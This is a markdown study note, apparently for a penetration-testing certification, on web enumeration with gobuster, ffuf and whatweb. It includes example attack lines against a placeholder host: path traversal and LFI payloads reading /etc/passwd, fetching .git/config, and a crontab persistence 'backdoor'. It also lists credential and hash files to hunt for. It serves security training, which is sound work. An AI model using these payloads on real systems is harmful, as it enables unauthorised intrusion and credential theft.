```markdown
---
tags:
  - cpts
  - penetration-testing
  - web-enumeration
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# Web Enumeration

> **🎯 Objective:** Discover and enumerate web assets using tools like gobuster, ffuf, and whatweb.

---

## 📋 Overview

Web enumeration involves discovering hidden directories, files, subdomains, and other web assets that may contain sensitive information or vulnerabilities. Commonly used tools include `gobuster`, `ffuf`, and `whatweb`.

**Key Concepts:**
- Web directory discovery
- Subdomain enumeration
- Content discovery using HTTP requests

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Using gobuster for directory brute-forcing
gobuster dir -u http://target.com -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt

# Using ffuf for subdomain enumeration
ffuf -u http://FUZZ.target.com -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -mc 200,403

# Using whatweb to gather information about web technologies and content
whatweb target.com
```

### Service-Specific Enumeration
```bash
# Enumerating hidden directories with gobuster
gobuster dir -u http://target.com/hidden -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt

# Using ffuf to find specific files like .git or .env
ffuf -u http://target.com/FUZZ -w /usr/share/seclists/Discovery/Web-Content/big.txt -e .git,.env

# Gathering detailed information about web technologies and content with whatweb
whatweb target.com --spider
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Outdated web applications | Potential exploitation of known vulnerabilities | High |
| Misconfigured access controls | Unauthorized access to sensitive data or functionality | Medium |
| Unprotected directories | Exposure of sensitive files and configurations | High |

### Misconfiguration Checklist
- [ ] Ensure all directories are properly secured with appropriate permissions.
- [ ] Disable directory listings in web server configuration.
- [ ] Verify that sensitive files (e.g., `.git`, `.env`) are not accessible via HTTP.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Directory Traversal
```bash
# Example of exploiting a directory traversal vulnerability
curl http://target.com/../../../../etc/passwd
```

### Attack Vector 2: File Inclusion Vulnerabilities
```bash
# Example of exploiting an LFI (Local File Inclusion) vulnerability
http://target.com/index.php?page=../../../../etc/passwd%00
```

### Attack Vector 3: Unauthorized Access to Sensitive Files
```bash
# Example of accessing a sensitive file via HTTP
curl http://target.com/.git/config
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Gaining higher privileges by exploiting misconfigured access controls
sudo -l
```

### Persistence & Lateral Movement
```bash
# Creating a backdoor to maintain persistence on the compromised system
echo 'command' >> /etc/crontab
```

---

## 🗺️ Exam Mental Model

```text
Web Enumeration -> Discovery (gobuster, ffuf) -> Vulnerability Identification (misconfigurations) -> Exploitation (directory traversal, LFI) -> Post-Exploitation (privilege escalation)
```

> [!SUCCESS] Web Enumeration Rule of Thumb
> Always use `whatweb` to gather detailed information about the web technologies and configurations before proceeding with more aggressive enumeration techniques.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Directory Traversal | WAF rules, IDS/IPS signatures | Proper configuration of access controls and directory listings |
| File Inclusion Vulnerabilities | WAF rules, code reviews | Input validation and sanitization |
| Unauthorized Access to Sensitive Files | Monitoring file access logs | Restricting permissions on sensitive files |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use `gobuster` for directory brute-forcing.
> 2. Employ `ffuf` for subdomain and file enumeration.
> 3. Utilize `whatweb` to gather detailed information about web technologies.

---

## 🔗 Related Topics

- [[Web Application Security]]
- [[Directory Traversal Attacks]]
- [[File Inclusion Vulnerabilities]]

---

## 🧪 Practice

- [ ] HTB Room: Web Enumeration
- [ ] CTF Challenge: Directory Brute-forcing
- [ ] Reproduce exploit manually without tools
```